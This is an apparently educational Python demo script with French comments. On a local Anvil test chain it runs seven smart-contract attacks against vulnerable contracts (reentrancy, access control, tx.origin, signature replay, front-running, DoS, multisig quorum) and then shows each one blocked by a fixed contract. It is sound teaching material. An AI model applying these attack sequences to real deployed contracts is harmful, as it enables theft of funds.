"""Démonstration en direct : chaque attaque contre le contrat vulnérable, puis contre le contrat corrigé.

    python script/demo.py                     tous les scénarios
    python script/demo.py reentrancy dos      seulement ceux-là
    python script/demo.py --pause             attend la touche Entrée avant chaque étape

Tout se passe sur une blockchain Anvil locale (127.0.0.1, chaîne 31337). Si aucune n'est ouverte,
le script lance la sienne et l'arrête à la fin. Aucun vrai ETH et aucune vraie clé privée.
"""

import argparse
import json
import os
import re
import secrets
import shutil
import subprocess
import sys
import time
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
LOCAL_CHAIN = 31337
ETHER = 10**18
DAY = 24 * 60 * 60

# Un proxy réseau (université, entreprise) ne doit pas intercepter les appels locaux.
ENV = {**os.environ, "NO_PROXY": "127.0.0.1", "no_proxy": "127.0.0.1", "NO_COLOR": "1"}
HTTP = urllib.request.build_opener(urllib.request.ProxyHandler({}))


class DemoError(Exception):
    """Un résultat ne correspond pas à ce qui était prévu."""


def rpc(url, method, *params):
    """Appel JSON-RPC direct au nœud Anvil."""
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    request = urllib.request.Request(url, body, {"Content-Type": "application/json"})
    with HTTP.open(request, timeout=10) as response:
        answer = json.load(response)
    if "error" in answer:
        raise DemoError(f"{method} : {answer['error']['message']}")
    return answer["result"]


def paint(text, color):
    codes = {"red": "31", "green": "32", "bold": "1", "grey": "90"}
    return f"\033[{codes[color]}m{text}\033[0m" if sys.stdout.isatty() else text


def ether(wei):
    return f"{wei / ETHER:g} ETH"


class Lab:
    """Le laboratoire déployé : contrats, comptes de test et commandes cast."""

    def __init__(self, url, pause):
        self.url = url
        self.pause = pause
        accounts = rpc(url, "eth_accounts")
        self.names = dict(zip(("propriétaire", "attaquant", "victime"), (accounts[0], accounts[1], accounts[3])))

    def deploy(self):
        # Un signataire éphémère sans fonds, distinct des comptes déverrouillés d'Anvil.
        wallet = self._cast("wallet", "new-mnemonic", "--json")
        if wallet.returncode:
            raise DemoError("Impossible de créer le signataire de démonstration.")
        payload = json.loads(wallet.stdout)
        data = payload.get("data", payload)
        self.mnemonic = data["mnemonic"]
        env = {**ENV, "ETHERSHIELD_DEMO_SIGNER": data["accounts"][0]["address"]}
        command = [
            "forge", "script", "script/DeployEtherShield.s.sol", "--rpc-url", self.url,
            "--unlocked", "--sender", self.names["propriétaire"], "--broadcast",
        ]
        result = subprocess.run(command, cwd=ROOT, env=env, capture_output=True, encoding="utf-8", errors="replace")
        if result.returncode:
            raise DemoError("déploiement impossible :\n" + (result.stderr or result.stdout)[-1500:])

        record = ROOT / "broadcast" / "DeployEtherShield.s.sol" / str(LOCAL_CHAIN) / "run-latest.json"
        for transaction in json.loads(record.read_text(encoding="utf-8"))["transactions"]:
            if transaction["transactionType"] == "CREATE":
                self.names[transaction["contractName"]] = transaction["contractAddress"]

    # --- Affichage ---

    def say(self, text):
        print(f"  {text}")

    def step(self, text):
        if self.pause:
            input(paint("  [Entrée pour continuer]", "grey"))
        print(f"\n  {paint(text, 'bold')}")

    # --- Transactions ---

    def _cast(self, *args):
        command = ["cast", *(str(self.names.get(arg, arg)) for arg in args)]
        return subprocess.run(command, cwd=ROOT, env=ENV, capture_output=True, encoding="utf-8", errors="replace")

    def _send(self, sender, contract, signature, args, value, options=()):
        function = signature if len(signature) < 40 else signature.split("(")[0] + "(...)"
        shown = "".join(f" {arg[:10]}..." if str(arg).startswith("0x") else f" {arg}" for arg in args)
        payment = f" --value {value}" if value else ""
        print(paint(f'  > cast send {contract} "{function}"{shown}{payment} --from {sender}', "grey"))

        extra = ["--value", value] if value else []
        return self._cast(
            "send", contract, signature, *args, *extra, *options, "--from", sender, "--unlocked", "--rpc-url", self.url
        )

    def send(self, sender, contract, signature, *args, value=None):
        """Envoie une transaction qui doit réussir."""
        result = self._send(sender, contract, signature, args, value)
        if result.returncode:
            raise DemoError(f"{contract}.{signature} a échoué : {result.stderr.strip()[:300]}")

    def refused(self, reason, sender, contract, signature, *args, value=None):
        """Envoie une transaction que le contrat doit refuser, avec la raison exacte."""
        result = self._send(sender, contract, signature, args, value)
        if result.returncode == 0:
            raise DemoError(f"{contract}.{signature} aurait dû être refusée ({reason})")

        # Une erreur personnalisée (custom error) apparaît sous la forme de son sélecteur.
        selector = self._cast("sig", reason).stdout.strip() if "(" in reason else reason
        if selector not in result.stderr:
            raise DemoError(f"raison inattendue : {result.stderr.strip()[:300]}")
        self.say(f'Transaction refusée : "{reason.split("(")[0]}"')

    def race(self, contract, signature, *args, value):
        """La victime envoie sa transaction. L'attaquant la voit en attente et envoie la même, plus chère."""
        hashes = {}
        rpc(self.url, "evm_setAutomine", False)
        try:
            for sender, tip in (("victime", 1), ("attaquant", 10)):
                # Anvil classe les transactions selon le prix maximal du gas : il monte donc avec le pourboire.
                fees = ["--priority-gas-price", f"{tip}gwei", "--gas-price", f"{tip + 10}gwei"]
                options = ["--async", "--gas-limit", 300000, *fees]
                result = self._send(sender, contract, signature, args, value, options)
                if result.returncode:
                    raise DemoError(f"envoi impossible : {result.stderr.strip()[:300]}")
                hashes[sender] = result.stdout.strip()
                self.say(f"{sender} : pourboire de {tip} gwei au validateur, transaction en attente dans le mempool")
            rpc(self.url, "evm_mine")
        finally:
            rpc(self.url, "evm_setAutomine", True)

        receipts = {name: rpc(self.url, "eth_getTransactionReceipt", tx) for name, tx in hashes.items()}
        accepted = {name: receipt["status"] == "0x1" for name, receipt in receipts.items()}
        for name in sorted(receipts, key=lambda name: int(receipts[name]["transactionIndex"], 16)):
            place = int(receipts[name]["transactionIndex"], 16) + 1
            self.say(f"Bloc miné, position {place} : {name}, transaction {'acceptée' if accepted[name] else 'refusée'}")
        return accepted

    # --- Lecture de l'état ---

    def read(self, contract, signature, *args):
        result = self._cast("call", contract, signature, *args, "--rpc-url", self.url)
        if result.returncode:
            raise DemoError(f"lecture impossible : {result.stderr.strip()[:300]}")
        return result.stdout.split()[0]

    def balance(self, name):
        return int(rpc(self.url, "eth_getBalance", self.names[name], "latest"), 16)

    def expect_balance(self, name, expected):
        balance = self.balance(name)
        self.say(f"{name} contient {ether(balance)}")
        if balance != expected * ETHER:
            raise DemoError(f"{name} : {ether(balance)} au lieu de {expected} ETH")

    def expect_account(self, contract, signature, expected):
        address = self.read(contract, signature)
        owner = next((name for name, value in self.names.items() if value.lower() == address.lower()), address)
        self.say(f"{contract}.{signature.split('(')[0]} = {owner}")
        if owner != expected:
            raise DemoError(f"{signature} : {owner} au lieu de {expected}")

    def advance(self, seconds):
        rpc(self.url, "evm_increaseTime", seconds)
        rpc(self.url, "evm_mine")

    # --- Signatures de démonstration ---

    def sign(self, *args):
        result = self._cast("wallet", "sign", *args, "--mnemonic", self.mnemonic, "--mnemonic-index", 0)
        if result.returncode:
            raise DemoError("Signature de démonstration impossible.")
        signature = re.search(r"0x([0-9a-fA-F]{130})", result.stdout)[1]
        return int(signature[128:], 16), "0x" + signature[:64], "0x" + signature[64:128]


# --------------------------------------------------------------------
# Scénarios : une fonction pour l'attaque, une pour la version corrigée
# --------------------------------------------------------------------


def reentrancy_attack(lab):
    lab.send("victime", "VulnerableVault", "deposit()", value="5ether")
    lab.send("attaquant", "ReentrancyAttacker", "attack()", value="1ether")
    lab.expect_balance("VulnerableVault", 0)
    lab.expect_balance("ReentrancyAttacker", 6)


def reentrancy_fixed(lab):
    lab.send("victime", "SecureVault", "deposit()", value="5ether")
    lab.send("attaquant", "SecureReentrancyAttacker", "attack()", value="1ether")
    lab.expect_balance("SecureVault", 5)
    lab.expect_balance("SecureReentrancyAttacker", 1)


def access_attack(lab):
    lab.send("attaquant", "VulnerableAccessControl", "setTreasury(address)", "attaquant")
    lab.expect_account("VulnerableAccessControl", "treasury()(address)", "attaquant")


def access_fixed(lab):
    reason = "AccessControlUnauthorizedAccount(address,bytes32)"
    lab.refused(reason, "attaquant", "SecureAccessControl", "setTreasury(address)", "attaquant")


def tx_origin_attack(lab):
    lab.expect_balance("VulnerableTxOrigin", 5)
    lab.say("Le propriétaire est piégé : il appelle le contrat de l'attaquant.")
    lab.send("propriétaire", "TxOriginAttacker", "trickOwner()")
    lab.expect_balance("VulnerableTxOrigin", 0)
    lab.expect_balance("TxOriginAttacker", 5)


def tx_origin_fixed(lab):
    lab.refused("Not owner", "propriétaire", "SecureTxOriginAttacker", "trickOwner()")
    lab.expect_balance("SecureTxOrigin", 5)


def signature_attack(lab):
    lab.say("Le propriétaire signe UNE autorisation de 1 ETH pour l'attaquant.")
    message = lab.names["attaquant"][2:] + f"{ETHER:064x}"
    digest = lab._cast("keccak", "0x" + message).stdout.strip()
    signature = lab.sign("--no-hash", digest)

    lab.expect_balance("VulnerableSignatureReplay", 5)
    lab.say("L'attaquant présente cinq fois la même signature.")
    for _ in range(5):
        function = "withdrawWithSignature(address,uint256,uint8,bytes32,bytes32)"
        lab.send("attaquant", "VulnerableSignatureReplay", function, "attaquant", "1ether", *signature)
    lab.expect_balance("VulnerableSignatureReplay", 0)


def signature_fixed(lab):
    deadline = int(rpc(lab.url, "eth_getBlockByNumber", "latest", False)["timestamp"], 16) + 3600
    fields = {"recipient": "address", "amount": "uint256", "nonce": "uint256", "deadline": "uint256"}
    typed_data = {
        "types": {
            "EIP712Domain": [
                {"name": "chainId", "type": "uint256"},
                {"name": "verifyingContract", "type": "address"},
            ],
            "Withdraw": [{"name": name, "type": kind} for name, kind in fields.items()],
        },
        "primaryType": "Withdraw",
        "domain": {"chainId": LOCAL_CHAIN, "verifyingContract": lab.names["SecureSignatureReplay"]},
        "message": {
            "recipient": lab.names["attaquant"],
            "amount": str(ETHER),
            "nonce": "0",
            "deadline": str(deadline),
        },
    }
    lab.say("La signature contient maintenant un nonce, une date limite, le contrat et la blockchain.")
    signature = lab.sign("--data", json.dumps(typed_data))

    function = "withdrawWithSignature(address,uint256,uint256,uint8,bytes32,bytes32)"
    call = ("attaquant", "SecureSignatureReplay", function, "attaquant", "1ether", deadline, *signature)
    lab.send(*call)
    lab.refused("Invalid signature", *call)
    lab.expect_balance("SecureSignatureReplay", 4)


def front_running_attack(lab):
    accepted = lab.race("VulnerableAuction", "bid()", value="2ether")
    if accepted != {"victime": False, "attaquant": True}:
        raise DemoError(f"ordre inattendu : {accepted}")
    lab.expect_account("VulnerableAuction", "highestBidder()(address)", "attaquant")


def front_running_fixed(lab):
    secret = "0x" + secrets.token_hex(32)
    formula = "computeCommitment(address,uint256,bytes32)(bytes32)"
    commitment = lab.read("SecureAuction", formula, "victime", "2ether", secret)
    lab.say("Phase 1 : la victime publie une empreinte. L'attaquant la recopie sans connaître le montant.")
    lab.send("victime", "SecureAuction", "commitBid(bytes32)", commitment)
    lab.send("attaquant", "SecureAuction", "commitBid(bytes32)", commitment)

    lab.advance(DAY)
    lab.say("Phase 2 : l'attaquant voit le montant et le secret dans le mempool et passe devant.")
    accepted = lab.race("SecureAuction", "revealBid(uint256,bytes32)", "2ether", secret, value="2ether")
    if accepted != {"victime": True, "attaquant": False}:
        raise DemoError(f"ordre inattendu : {accepted}")
    lab.expect_account("SecureAuction", "highestBidder()(address)", "victime")


def dos_attack(lab):
    lab.send("victime", "VulnerableRefundAuction", "bid()", value="1ether")
    lab.send("attaquant", "DosAttacker", "placeBid(address)", "VulnerableRefundAuction", value="2ether")
    lab.say("La victime veut surenchérir, mais le contrat de l'attaquant refuse son remboursement.")
    lab.refused("Refund failed", "victime", "VulnerableRefundAuction", "bid()", value="3ether")
    lab.expect_account("VulnerableRefundAuction", "highestBidder()(address)", "DosAttacker")


def dos_fixed(lab):
    lab.send("victime", "SecureRefundAuction", "bid()", value="1ether")
    lab.send("attaquant", "DosAttacker", "placeBid(address)", "SecureRefundAuction", value="2ether")
    lab.send("victime", "SecureRefundAuction", "bid()", value="3ether")
    lab.expect_account("SecureRefundAuction", "highestBidder()(address)", "victime")


def multisig_attack(lab):
    lab.say("Il faut 2 propriétaires sur 3 pour payer. L'attaquant est l'un des trois.")
    lab.expect_balance("VulnerableMultisig", 5)
    lab.send("attaquant", "VulnerableMultisig", "propose(address,uint256)", "attaquant", "5ether")
    lab.send("attaquant", "VulnerableMultisig", "approve(uint256)", 0)
    lab.send("attaquant", "VulnerableMultisig", "approve(uint256)", 0)
    lab.send("attaquant", "VulnerableMultisig", "execute(uint256)", 0)
    lab.expect_balance("VulnerableMultisig", 0)


def multisig_fixed(lab):
    lab.send("attaquant", "SecureMultisig", "propose(address,uint256)", "attaquant", "5ether")
    lab.send("attaquant", "SecureMultisig", "approve(uint256)", 0)
    lab.refused("Already approved", "attaquant", "SecureMultisig", "approve(uint256)", 0)
    lab.refused("Not enough approvals", "attaquant", "SecureMultisig", "execute(uint256)", 0)
    lab.expect_balance("SecureMultisig", 5)


SCENARIOS = {
    "reentrancy": ("Reentrancy", reentrancy_attack, reentrancy_fixed),
    "acces": ("Contrôle d'accès", access_attack, access_fixed),
    "txorigin": ("Usage de tx.origin", tx_origin_attack, tx_origin_fixed),
    "signature": ("Rejeu de signature", signature_attack, signature_fixed),
    "frontrunning": ("Front-running", front_running_attack, front_running_fixed),
    "dos": ("Déni de service", dos_attack, dos_fixed),
    "multisig": ("Quorum du multisig", multisig_attack, multisig_fixed),
}


def chain_id(url):
    """Identifiant de la blockchain qui écoute à cette adresse, ou None si rien n'écoute."""
    try:
        return int(rpc(url, "eth_chainId"), 16)
    except OSError:
        return None


def start_anvil(url, port):
    process = subprocess.Popen(
        ["anvil", "--port", str(port)], env=ENV, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    for _ in range(100):
        if chain_id(url) is not None:
            return process
        if process.poll() is not None:
            break
        time.sleep(0.1)
    process.kill()
    raise DemoError(f"Anvil n'a pas démarré sur le port {port}")


def play(lab, names):
    for number, name in enumerate(names, 1):
        title, attack, fixed = SCENARIOS[name]
        print("\n" + paint(f"=== {number}. {title} ===", "bold"))
        lab.step("AVANT correction : attaque du contrat vulnérable")
        attack(lab)
        print("  " + paint("ATTAQUE RÉUSSIE", "red"))
        lab.step("APRÈS correction : même attaque sur le contrat corrigé")
        fixed(lab)
        print("  " + paint("ATTAQUE BLOQUÉE", "green"))


def main():
    parser = argparse.ArgumentParser(description="Démonstration EtherShield sur une blockchain Anvil locale.")
    parser.add_argument("scenarios", nargs="*", metavar="scenario", help="parmi : " + ", ".join(SCENARIOS))
    parser.add_argument("--pause", action="store_true", help="attendre Entrée avant chaque étape")
    parser.add_argument("--port", type=int, default=8545, help="port local d'Anvil (8545 par défaut)")
    options = parser.parse_args()

    unknown = [name for name in options.scenarios if name not in SCENARIOS]
    if unknown:
        parser.error(f"scénario inconnu : {', '.join(unknown)} (choix : {', '.join(SCENARIOS)})")
    names = options.scenarios or list(SCENARIOS)

    for tool in ("forge", "cast", "anvil"):
        if not shutil.which(tool):
            raise DemoError(f"{tool} est introuvable : installez Foundry et rouvrez le terminal")

    url = f"http://127.0.0.1:{options.port}"
    chain = chain_id(url)
    if chain not in (None, LOCAL_CHAIN):
        raise DemoError(f"le port {options.port} sert la chaîne {chain} : seule la chaîne locale {LOCAL_CHAIN} est permise")

    anvil = start_anvil(url, options.port) if chain is None else None
    try:
        print(f"Anvil {'lancé par ce script' if anvil else 'déjà ouvert'} : {url} (chaîne {LOCAL_CHAIN})")
        print("Compilation et déploiement du laboratoire...")
        lab = Lab(url, options.pause)
        lab.deploy()
        play(lab, names)
    finally:
        if anvil:
            anvil.terminate()
            anvil.wait()

    print("\n" + paint(f"Bilan : {len(names)} attaque(s) réussie(s) avant correction, toutes bloquées après.", "bold"))


if __name__ == "__main__":
    for stream in (sys.stdout, sys.stderr):
        stream.reconfigure(encoding="utf-8", errors="replace")
    os.system("")  # active les couleurs dans les anciennes consoles Windows
    try:
        main()
    except DemoError as error:
        sys.exit(f"\nÉCHEC : {error}")
    except KeyboardInterrupt:
        sys.exit("\nDémonstration interrompue.")
